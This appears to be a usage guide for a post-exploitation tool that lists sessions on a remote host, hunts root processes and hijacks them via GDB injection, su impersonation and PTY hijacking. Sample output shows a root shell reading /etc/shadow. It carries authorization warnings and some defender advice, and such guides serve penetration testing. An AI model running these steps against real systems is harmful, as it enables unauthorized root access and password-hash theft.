# Session Hijacking & Privilege Escalation Guide

**WARNING: This tool contains capabilities for session hijacking and privilege escalation. Only use on systems you own or have explicit written authorization to test. Unauthorized access is illegal.**

## Legal & Ethical Warning

**CRITICAL**: These features are for:
- Authorized penetration testing
- Security research on your own systems
- Educational purposes in controlled environments
- Bug bounty programs with explicit permission

**DO NOT USE** for:
- Unauthorized access to systems
- Malicious activities
- Any illegal purposes

Unauthorized access to computer systems is a criminal offense in most jurisdictions.

## Features

### 1. List Active Sessions

See who is logged in and what sessions are active:

```bash
./smart_network_tool.py sessions 192.168.1.100:8888
```

**Shows:**
- Logged in users
- Active shell sessions
- Process IDs
- User names
- Running commands

### 2. Find Root Sessions

Automatically find sessions running as root:

```bash
./smart_network_tool.py find-root 192.168.1.100:8888
```

**What it does:**
- Scans for root user sessions
- Lists all root processes
- Attempts privilege escalation via root sessions
- Shows escalation results

### 3. Leverage Existing Session

Use an existing session to execute commands:

```bash
# Interactive mode
./smart_network_tool.py leverage 192.168.1.100:8888 1234

# Single command
./smart_network_tool.py leverage 192.168.1.100:8888 1234 --command "id"
```

## Use Cases

### Use Case 1: Security Assessment

During authorized penetration testing:

```bash
# 1. Connect to target server
./smart_network_tool.py mesh connect 192.168.1.100

# 2. Check active sessions
./smart_network_tool.py sessions 192.168.1.100:8888

# 3. Find root sessions
./smart_network_tool.py find-root 192.168.1.100:8888

# 4. Leverage root session if found
./smart_network_tool.py leverage 192.168.1.100:8888 <root_pid>
```

### Use Case 2: Incident Response

During authorized incident investigation:

```bash
# Check who is logged in
./smart_network_tool.py sessions 192.168.1.100:8888

# Investigate suspicious sessions
./smart_network_tool.py leverage 192.168.1.100:8888 <suspicious_pid> --command "ps aux"
```

### Use Case 3: Privilege Escalation Testing

In authorized security testing:

```bash
# Find root sessions
./smart_network_tool.py find-root 192.168.1.100:8888

# If root session found, leverage it
./smart_network_tool.py leverage 192.168.1.100:8888 <root_pid>

# In interactive mode:
[PID 1234]$ whoami
[PID 1234]$ id
[PID 1234]$ cat /etc/shadow
```

## How It Works

### Session Discovery

1. **Query Active Sessions**: Uses `who`, `w`, and `ps` commands
2. **Identify Users**: Maps processes to users
3. **Find Root Sessions**: Filters for root/UID 0 processes
4. **List Details**: Shows PID, user, process name

### Privilege Escalation Methods

1. **Process Injection**: Attempts to inject commands into target process
2. **User Impersonation**: Executes commands as the target user
3. **PTY Hijacking**: (Advanced) Attempts to hijack pseudo-terminal

### Leveraging Sessions

1. **Target Selection**: Choose a process ID (PID)
2. **Command Execution**: Execute commands in context of that session
3. **Interactive Mode**: Continuous command execution
4. **Single Command**: One-time execution

## Example Workflow

### Step 1: Connect to Server

```bash
./smart_network_tool.py mesh connect 192.168.1.100 --port 8888
```

### Step 2: Check Active Sessions

```bash
./smart_network_tool.py sessions 192.168.1.100:8888
```

**Output:**
```
ACTIVE SESSIONS: 192.168.1.100:8888
================================================================================

Logged in users:
root     pts/0        2024-01-01 12:00 (192.168.1.50)
alice    pts/1        2024-01-01 12:05 (192.168.1.51)

Active Sessions: 5

PID        User           Process            Command
----------------------------------------------------------------------
1234       root           bash               /bin/bash
5678       alice          sshd               sshd: alice@pts/1
```

### Step 3: Find Root Sessions

```bash
./smart_network_tool.py find-root 192.168.1.100:8888
```

**Output:**
```
ROOT SESSION HUNT: 192.168.1.100:8888
================================================================================

[+] Found 1 root session(s):

  PID: 1234, User: root, Process: bash

[*] Attempting escalation via PID 1234...
[+] Escalation attempt result:
uid=0(root) gid=0(root) groups=0(root)
Executed as: root
```

### Step 4: Leverage Root Session

```bash
./smart_network_tool.py leverage 192.168.1.100:8888 1234
```

**Interactive Session:**
```
LEVERAGE SESSION: PID 1234 on 192.168.1.100:8888
Type 'exit' to quit
================================================================================

[PID 1234]$ whoami
root
[PID 1234]$ id
uid=0(root) gid=0(root) groups=0(root)
[PID 1234]$ cat /etc/shadow
root:$6$...
[PID 1234]$ exit
```

## Technical Details

### Session Information Sources

- **`who` command**: Shows logged in users
- **`w` command**: Shows active users and their processes
- **`ps` command**: Lists all processes
- **`psutil` library**: (if available) Direct process access

### Escalation Techniques

1. **GDB Injection**: Uses GDB to attach and inject commands
2. **SU Impersonation**: Uses `su` to execute as target user
3. **Process Context**: Executes in context of target process

### Limitations

- Requires appropriate permissions on target system
- May not work on all operating systems
- Some techniques require root access on target
- Modern systems may have protections against these methods

## Security Considerations

### For Defenders

If you're defending against these techniques:

1. **Monitor Active Sessions**: Regularly check `who` and `w`
2. **Limit Root Sessions**: Minimize root logins
3. **Process Monitoring**: Monitor for unusual process attachments
4. **Audit Logs**: Enable comprehensive audit logging
5. **Access Controls**: Implement strict access controls
6. **Session Management**: Use session management tools

### For Attackers (Authorized Testing Only)

1. **Get Authorization**: Always get written permission
2. **Document Everything**: Keep detailed logs
3. **Follow Scope**: Stay within authorized scope
4. **Report Findings**: Document all findings
5. **Clean Up**: Remove any artifacts after testing

## Ethical Guidelines

1. **Authorization Required**: Never test without explicit permission
2. **Scope Limitation**: Only test authorized systems
3. **Responsible Disclosure**: Report vulnerabilities responsibly
4. **No Data Exfiltration**: Don't access or copy unauthorized data
5. **Minimal Impact**: Minimize impact on target systems
6. **Documentation**: Document all activities

## Legal Disclaimer

This tool is provided for educational and authorized security testing purposes only. Users are solely responsible for ensuring they have proper authorization before using these features. Unauthorized access to computer systems is illegal and may result in criminal prosecution.

The authors and contributors are not responsible for misuse of this tool.

## Troubleshooting

### "No root sessions found"

- System may not have root sessions active
- Root sessions may be protected
- Try checking all sessions first: `sessions` command

### "Escalation failed"

- May require additional permissions
- Target system may have protections
- Try different escalation methods
- Check if process is still running

### "Permission denied"

- May need root access on target system
- Check user permissions
- Verify mesh connection is working

## Best Practices

1. **Always get authorization** before testing
2. **Use in isolated environments** for learning
3. **Document all activities** for reporting
4. **Follow responsible disclosure** practices
5. **Respect scope limitations**
6. **Clean up after testing**

